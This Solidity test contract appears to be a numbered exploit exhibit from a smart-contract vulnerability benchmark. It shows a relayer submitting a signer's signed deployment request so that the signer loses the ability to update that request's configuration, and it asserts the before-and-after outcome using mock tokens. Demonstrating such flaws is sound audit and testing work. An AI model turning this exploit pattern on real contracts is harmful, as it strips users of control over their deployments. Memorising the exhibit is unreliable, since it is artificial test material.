// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_293_L10_r1 is ExhibitHarness {
    address private signer;
    address private relayer;

    bytes32 private constant CONTROL_PROJECT = keccak256("control-project");
    bytes32 private constant ATTACK_PROJECT = keccak256("attack-project");
    string private constant PROPOSAL = "base64-proposal";
    string private constant SERVER = "server-url";
    string private constant UPDATED = "updated-config";

    function exploit() internal override {
        signer = vm.addr(0xA11CE);
        relayer = address(0xB0B);

        _victim(signer);
        _attacker(relayer);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _configurePayment();
        _fundSigner();

        vm.prank(signer);
        bytes32 controlReq = blueprint.createAgentWithToken(
            CONTROL_PROJECT, PROPOSAL, workerAddress, SERVER, address(mockToken)
        );

        vm.prank(signer);
        bool okBefore = _probe(
            "updateConfig",
            address(blueprint),
            abi.encodeWithSignature(
                "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
                address(mockToken),
                CONTROL_PROJECT,
                controlReq,
                UPDATED
            )
        );
        assertTrue(okBefore, "control update failed");

        bytes32 digest = blueprint.getRequestDeploymentDigest(ATTACK_PROJECT, PROPOSAL, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(relayer);
        bytes32 attackReq = blueprint.createAgentWithTokenWithSig(
            ATTACK_PROJECT, PROPOSAL, workerAddress, SERVER, address(mockToken), sig
        );

        vm.prank(signer);
        bool okAfter = _probe(
            "updateConfig",
            address(blueprint),
            abi.encodeWithSignature(
                "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
                address(mockToken),
                ATTACK_PROJECT,
                attackReq,
                UPDATED
            )
        );
        assertFalse(okAfter, "operation still works");
    }

    function _configurePayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1);
    }

    function _fundSigner() private {
        mockToken.mint(signer, 1000);
        vm.prank(signer);
        mockToken.approve(address(blueprint), type(uint256).max);
    }
}
